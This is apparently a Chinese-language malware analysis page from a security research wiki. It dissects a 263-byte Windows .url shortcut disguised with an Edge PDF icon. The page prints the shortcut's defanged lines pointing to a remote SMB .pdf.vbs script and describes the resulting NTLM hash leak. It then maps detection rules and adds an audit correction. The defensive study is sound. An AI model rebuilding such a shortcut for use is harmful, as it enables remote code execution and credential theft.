---
title: "Windows 2026-06 裸 IP SMB 远程执行 .url 快捷方式 List of Required items.url（file:///\\77.110.114.50 + Edge PDF 图标实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "SMB-UNC-URL-Dropper"
sha256: 7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2
first_seen: "2026-06-05"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\7dd48c0b0d885936\\7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.url"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows .url shortcut", "SMB/UNC remote path"]
coercion_mechanisms: ["procurement required-items lure", "PDF icon masquerade"]
evasion_techniques: ["double extension pdf.vbs", "bare-IP SMB path"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-06 裸 IP SMB 远程执行 .url 快捷方式 List of Required items.url（file:///\\77.110.114.50 + Edge PDF 图标实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2` |
| **归档 SHA-256（MalwareBazaar）** | `7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2` |
| **原始文件名 / 类型** | `List of Required items and services.url` / `url`（`263` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `SMB-UNC-URL-Dropper` |
| **首次捕获日期 / 情报标签** | `2026-06-05` / `url` |
| **本地解包实样路径** | [7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/7dd48c0b0d885936/7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.url) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7dd48c0b0d885936\7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.url`) |
| **本地原始加密归档路径** | [7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip`) |
| **挂载父页面** | [[[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案]] |

## 2. 实样深度逆向摘要

2026-06-05 实时捕获的 263 字节高危 `.url` 互联网快捷方式 **`List of Required items and services.url`**。文件仅需 6 行纯文本即造成双重威胁：利用 **`IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`（`IconIndex=11`）** 伪装成普通 Edge PDF 文档图标，同时将目标指向境外裸 IP 的远程 SMB 共享双扩展名脚本 **`URL=file:///\\77[.]110[.]114[.]50\Downloads\List of Required items and services[.]pdf[.]vbs`**，不仅在双击时直接拉起远程 `.vbs`，更会在系统尝试建立 SMB 连接时自动泄露当前域用户的 **Net-NTLMv2 凭据哈希**！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`url` / `263` 字节
- 6 行纯文本全链实证：`URL=file:///\\77[.]110[.]114[.]50\Downloads\List of Required items and services[.]pdf[.]vbs` + `IconFile=...\msedge[.]exe` + `IconIndex=11`。

## 4. 真实诱导与攻击链还原

以采购需求清单 ZIP 发送伪装 PDF 图标的 `.url` -> 受害者双击触发 Windows SMB 访问 `77[.]110[.]114[.]50` -> 同步泄露 Net-NTLMv2 哈希并调用 `wscript.exe` 直接执行远程共享内的 `.pdf.vbs` 恶意脚本。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.url` 文件内 `URL=file://` 指向公网裸 IP 或外部 SMB/WebDAV 共享路径直接 100% 静态判黑；`HSDR` 拦截向公网 IP 发起的出站 SMB/WebDAV 载荷执行。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含 SG：263 字节纯文本 .url 可按 SMB/UNC 裸 IP 路径与 .pdf.vbs 双扩展名规则直接静态命中。
- **落盘二进制精确校验**：`SHA-256 = 7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7dd48c0b0d885936/7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.url)

**实证复核摘要**：纯文本实证该 .url 通过裸 IP 的 SMB/UNC 路径与 .pdf.vbs 双扩展名投递远程脚本，并借本地 Edge 图标伪装为 PDF 文档；工件内无任何 UI 密码框或权限弹窗。静态边界：全文仅 263 字节，远程 VBS 内容及哈希外泄时序未在 GT 中实测。

**本地磁盘实测证据锚点**：
- URL 字段为 file:///\\77[.]110[.]114[.]50\Downloads\List of Required items and services.pdf.vbs，以 .pdf.vbs 双扩展名指向裸 IP 的 SMB 共享。
- IconFile 指向本地 C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe 且 IconIndex=11，快捷方式对外呈现为 Edge/PDF 文档图标。

**自查纠偏记录（较旧版报告修正项）**：
- MD 将 NTLMv2 哈希外泄归因于图标加载，但 IconFile 指向本地 msedge.exe；哈希外泄需实际解析远程 UNC 路径，GT 未实测该时序，该表述应降级为推断。
<!-- CLAUDE_AUDIT_END -->
